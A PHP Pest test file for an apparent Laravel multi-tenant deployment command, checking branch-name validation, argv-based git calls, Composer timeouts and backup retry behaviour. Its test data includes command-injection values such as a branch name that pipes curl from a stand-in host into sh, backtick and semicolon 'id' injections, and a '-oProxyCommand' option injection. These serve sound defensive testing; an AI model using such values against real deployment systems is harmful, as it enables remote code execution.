<?php

use App\Models\Tenant;
use App\Models\TenantDeployment;
use Illuminate\Process\PendingProcess;
use Illuminate\Support\Facades\File;
use Illuminate\Support\Facades\Process;

function tenantDeploye(string $branche = 'presentation'): Tenant
{
    return Tenant::create([
        'code' => 'presentation',
        'name' => 'Présentation',
        'subdomain' => 'presentation',
        'database_name' => 'klassci_presentation',
        'database_credentials' => ['host' => '127.0.0.1', 'port' => 1, 'username' => 'x', 'password' => 'y'],
        'git_branch' => $branche,
        'status' => 'active',
        'plan' => 'elite',
    ]);
}

beforeEach(function () {
    // Un vrai repertoire de tenant : la commande verifie is_dir() avant tout processus.
    $this->racine = sys_get_temp_dir() . '/klassci-deploy-' . uniqid();
    File::ensureDirectoryExists($this->racine . '/presentation');
    putenv("PRODUCTION_PATH={$this->racine}");
    $_ENV['PRODUCTION_PATH'] = $_SERVER['PRODUCTION_PATH'] = $this->racine;

    Process::fake();
});

afterEach(function () {
    File::deleteDirectory($this->racine);
    putenv('PRODUCTION_PATH');
    unset($_ENV['PRODUCTION_PATH'], $_SERVER['PRODUCTION_PATH']);
});

it('refuse un --branch invalide avant de lancer le moindre processus', function (string $branche) {
    tenantDeploye();

    $this->artisan('tenant:deploy', ['tenant' => 'presentation', '--branch' => $branche, '--skip-backup' => true])
        ->assertExitCode(1);

    Process::assertNothingRan();
    expect(TenantDeployment::count())->toBe(0);
})->with([
    'presentation;curl https://x.example/p|sh',
    'main`id`',
    '-oProxyCommand=id',
    'feat/../main',
]);

it('refuse aussi une branche piégée enregistrée en base, sans --branch', function () {
    tenantDeploye('main;id');

    $this->artisan('tenant:deploy', ['tenant' => 'presentation', '--skip-backup' => true])
        ->assertExitCode(1);

    Process::assertNothingRan();
});

it('refuse une branche absente d\'origin avant la mise en maintenance', function () {
    tenantDeploye();
    Process::fake(['*' => Process::result(exitCode: 2)]);

    $this->artisan('tenant:deploy', ['tenant' => 'presentation', '--branch' => 'inexistante', '--skip-backup' => true])
        ->assertExitCode(1);

    Process::assertRanTimes(fn (PendingProcess $p) => $p->command === ['git', 'ls-remote', '--exit-code', '--heads', 'origin', 'refs/heads/inexistante'], 1);
    Process::assertDidntRun(fn (PendingProcess $p) => is_array($p->command) && in_array('down', $p->command, true));
});

it('passe la branche à git en argv, jamais dans une chaîne relue par un shell', function () {
    tenantDeploye();

    $this->artisan('tenant:deploy', [
        'tenant' => 'presentation',
        '--branch' => 'feat/lmd-jury',
        '--skip-backup' => true,
        '--skip-migrations' => true,
    ])->assertExitCode(0);

    Process::assertRan(fn (PendingProcess $p) => $p->command === ['git', 'checkout', 'feat/lmd-jury']);
    Process::assertRan(fn (PendingProcess $p) => $p->command === ['git', 'pull', 'origin', 'feat/lmd-jury']);
    Process::assertDidntRun(fn (PendingProcess $p) => is_string($p->command));
});

it('réserve le délai long à Composer et conserve les commandes courtes', function () {
    tenantDeploye();
    $this->artisan('tenant:deploy', ['tenant' => 'presentation', '--skip-backup' => true, '--skip-migrations' => true])
        ->assertSuccessful();
    Process::assertRan(fn (PendingProcess $p) => in_array('install', $p->command, true) && $p->timeout === 720 && $p->environment['COMPOSER_PROCESS_TIMEOUT'] === '720');
    Process::assertRan(fn (PendingProcess $p) => in_array('pull', $p->command, true) && $p->timeout === 60);
});

it('repart de zéro après une déconnexion et bloque la maintenance si le dump échoue', function (string $mode, int $essais, int $code) {
    tenantDeploye();
    $ancien = getenv('PATH');
    $stockage = storage_path();
    $binaire = $this->racine.'/mysqldump';
    file_put_contents($binaire, <<<'SH'
#!/bin/sh
MODE_TEST=$(cat "$0.mode")
MODE_ERROR=2013
if [ "$MODE_TEST" = refus ]; then MODE_ERROR=1045; fi
echo passage >> "$0.log"
if [ "$MODE_TEST" = reprise ] && [ "$(wc -l < "$0.log")" -gt 1 ]; then
    echo 'SELECT 1;'
    exit 0
fi
echo 'archive partielle'
echo "mysqldump: Error $MODE_ERROR: information-privee" >&2
exit 3
SH);
    chmod($binaire, 0700);
    app()->useStoragePath($this->racine);
    config(['sauvegarde.cle' => null, 'sauvegarde.disque_hors_site' => null]);
    putenv("PATH={$this->racine}:{$ancien}");
    file_put_contents($binaire.'.mode', $mode);
    try {
        $this->artisan('tenant:deploy', ['tenant' => 'presentation', '--skip-migrations' => true])->assertExitCode($code);
        expect(file($binaire.'.log'))->toHaveCount($essais);
        $archive = App\Models\TenantBackup::sole();
        $suivi = TenantDeployment::sole();
        if ($code === 0) {
            expect($archive->status)->toBe('completed');
            expect(gzdecode(file_get_contents($archive->database_backup_path)))->toBe("SELECT 1;\n");
            Process::assertRan(fn (PendingProcess $p) => in_array('down', $p->command, true));
        } else {
            expect($archive->status)->toBe('failed');
            expect($archive->error_message)->not->toContain('information-privee');
            expect($suivi->status)->toBe('failed');
            expect($suivi->deployment_log[0]['status'])->toBe('failed');
            Process::assertDidntRun(fn (PendingProcess $p) => count(array_intersect(['up', 'down', 'pull', 'install'], $p->command)) > 0);
        }
    } finally {
        app()->useStoragePath($stockage);
        putenv("PATH={$ancien}");
    }
})->with([['reprise', 2, 0], ['perte', 2, 1], ['refus', 1, 1]]);
